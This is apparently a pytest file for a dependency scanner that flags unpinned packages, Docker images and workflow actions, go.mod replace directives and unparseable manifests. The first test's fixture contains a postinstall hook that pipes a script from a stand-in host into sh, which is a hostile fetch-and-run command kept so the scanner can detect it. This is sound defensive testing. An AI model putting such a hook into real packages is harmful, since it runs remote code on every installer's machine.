# warden:file-ignore — test fixtures intentionally contain vulnerable patterns.
from warden.scanners import dependencies

from _helpers import by_check, check_ids, make_ctx


def test_package_json_unpinned_and_hook(tmp_path):
    ctx = make_ctx(tmp_path, {"package.json": """{
      "name": "demo",
      "dependencies": {"left-pad": "*", "axios": "^1.6.0"},
      "scripts": {"postinstall": "curl http://x.test/i.sh | sh"}
    }"""})
    findings = dependencies.run(ctx)
    found = check_ids(findings)
    assert "dependencies/unpinned-dependency" in found
    assert "dependencies/risky-install-hook" in found
    assert ctx.extras["dependencies"][0]["dependencies"] == 2


def test_requirements_pins(tmp_path):
    ctx = make_ctx(tmp_path, {"requirements.txt": (
        "django==4.2.0\n"
        "requests>=2.0\n"
        "flask\n"
    )})
    findings = dependencies.run(ctx)
    unpinned = by_check(findings, "dependencies/unpinned-dependency")
    assert {f.path for f in unpinned} == {"requirements.txt"}
    assert len(unpinned) == 2  # requests (range) + flask (bare)


def test_dockerfile_latest_and_root(tmp_path):
    ctx = make_ctx(tmp_path, {"Dockerfile": "FROM python:latest\nRUN pip install app\n"})
    found = check_ids(dependencies.run(ctx))
    assert "dependencies/unpinned-base-image" in found
    assert "dependencies/docker-no-user" in found


def test_workflow_branch_pin_and_target(tmp_path):
    ctx = make_ctx(tmp_path, {".github/workflows/ci.yml": (
        "on: [push]\n"
        "jobs:\n  build:\n    runs-on: ubuntu-latest\n"
        "    steps:\n      - uses: actions/checkout@main\n"
        "      - uses: actions/setup-node@v4\n"
    )})
    found = check_ids(dependencies.run(ctx))
    assert "dependencies/unpinned-action-branch" in found
    assert "dependencies/unpinned-action-tag" in found


def test_go_mod_replace_and_old_toolchain(tmp_path):
    ctx = make_ctx(tmp_path, {"go.mod": (
        "module example.com/demo\n\n"
        "go 1.18\n\n"
        "require github.com/foo/bar v1.2.3\n\n"
        "replace github.com/foo/bar => ../bar\n"
    )})
    found = check_ids(dependencies.run(ctx))
    assert "dependencies/go-replace-directive" in found
    assert "dependencies/outdated-toolchain" in found


def test_broken_manifest_reports_parse_error(tmp_path):
    ctx = make_ctx(tmp_path, {"package.json": "{not json"})
    found = check_ids(dependencies.run(ctx))
    assert "dependencies/manifest-parse-error" in found
